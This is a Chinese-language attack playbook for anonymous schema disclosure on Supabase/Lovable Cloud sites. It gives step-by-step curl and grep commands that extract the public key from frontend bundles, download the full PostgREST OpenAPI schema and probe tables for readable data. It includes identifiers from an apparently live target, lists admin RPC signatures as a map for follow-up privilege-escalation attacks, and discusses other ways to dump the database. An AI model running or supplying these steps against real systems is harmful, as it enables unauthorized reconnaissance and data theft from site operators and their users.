# Supabase PostgREST /rest/v1/ 匿名全库结构泄露（前端 publishable key 打法）

## 原理
Supabase / Lovable Cloud 托管项目的数据面是 PostgREST，`GET /rest/v1/` 根路径对任何持有有效 key（publishable/anon 即可，无需登录态）的请求返回完整 Swagger 2.0 OpenAPI 文档：全部表、列名/类型、RPC 函数及参数签名。SPA 前端通常把 `SUPABASE_URL` + `SUPABASE_PUBLISHABLE_KEY` 硬编码进 JS bundle，因此 key 无需任何攻击手段即可提取。注意：publishable/anon key 是设计为公开的，漏洞定性不是「key 泄露」而是「公开 key + 数据面根路径未做限流/裁剪 → 全库 schema + 内部 RPC（含 admin 函数）结构级暴露」。

## 前置条件
- 目标前端为 Supabase / Lovable Cloud 技术栈（bundle 内出现 `SUPABASE_URL`、`SUPABASE_PUBLISHABLE_KEY`、`sb_publishable_` 或 `eyJ` 开头的 anon JWT）
- 无需任何账号，全程匿名

## 步骤

### 1) 从前端 bundle 提取数据面地址与 key
拉首页 HTML 收集 `/assets/*.js` chunk，逐个 grep：
```bash
curl -s https://<TARGET>/assets/<chunk>.js \
  | grep -oE '(SUPABASE_URL|SUPABASE_PUBLISHABLE_KEY|SUPABASE_PROJECT_ID)`?[^,;]{0,140}'
```
本靶实测（2026-11-05）：`/assets/ui-bits-dOGE6geK.js` → `SUPABASE_URL=https://c--89cce902-94dd-41a2-b501-a3210d79004d-prod.lovable.cloud`、`SUPABASE_PROJECT_ID=dqxpvtvtxpjhqjbvjyhy`（key 为 `sb_publishable_...` 形式，见 usage）。

### 2) 匿名拉全库 OpenAPI（核心动作）
```bash
curl -s -H "apikey: <KEY>" -H "Authorization: Bearer <KEY>" \
  "https://<SUPABASE_HOST>/rest/v1/" -o openapi.json -w '%{http_code} %{size_download}\n'
# 本靶 → 200, 163884 bytes
```
分析 paths（表 + RPC 全清单）：
```bash
python3 -c "import json;d=json.load(open('openapi.json'));ps=list(d['paths']);print(len(ps));[print(p) for p in ps]"
grep -oE '/rpc/[a-zA-Z0-9_]+' openapi.json | sort -u
grep -oE 'admin_[a-z_]+' openapi.json | sort -u
```
本靶 65 条 paths（`/profiles` `/trades` `/withdrawals` `/bank_accounts` `/ledger_entries` `/user_roles` `/audit_log` …）+ 39 条 `/rpc/*`，其中管理员函数签名完整可读：`admin_credit_user(_user_id,_amount,_reason)`、`admin_set_admin`、`admin_reveal_bank_account` 等——这是后续越权/管理面攻击的精确地图（同源可定位 `/admin/*` 前端管理路由）。

### 3) 逐表探测数据可读性（区分「结构泄露」与「数据泄露」）
```bash
curl -s -H "apikey: <KEY>" -H "Authorization: Bearer <KEY>" \
  "https://<SUPABASE_HOST>/rest/v1/<table>?select=*&limit=5"
```
- 返回 `[]` 且 `Content-Range: */0`（或空数组）→ RLS 拦住，仅结构泄露（medium）
- 返回真实数据行 → 数据泄露，升 high/critical

## 判据
- 步骤 2 返回 200 + 数十~数百 KB Swagger JSON 且 `.paths` 非空 → 结构泄露成立
- swagger `.host` 字段还会暴露真实后端项目域（本靶为 `dqxpvtvtxpjhqjbvjyhy.supabase.co:443`）

## 失败时的常见原因
- 少了 `apikey` 或 `Authorization` 头 → 401；两个头都要带
- 数据面路径不同：Lovable Cloud 为 `/rest/v1/`；自托管 PostgREST 可能挂在别的前缀，可从 bundle 里的 SUPABASE_URL 派生
- bundle 混淆/分包：key 不一定在主 chunk，遍历所有 `/assets/*.js` 再 grep；旧项目 key 是 JWT 形式（`eyJ...`，anon role），打法相同
- 若泄露的是 `service_role` key（`sb_secret_` / payload 里 role=service_role）则属另一档 critical，可直接全库读写，另案处理
- `/rest/v1/` 返回错误 JSON 而非 swagger → 该项目禁用了 OpenAPI 输出（新版 Supabase 可配置），路线证否

## 本靶负面信息（别再走）
- 同一 publishable key 直读业务表全部为空集（RLS 生效），拿不到业务数据行，本条定性 medium 结构泄露
- 想拖库需另寻途径（admin RPC 调用受 EXECUTE 权限约束、service key 不可得等），不要反复用 publishable key 扫表
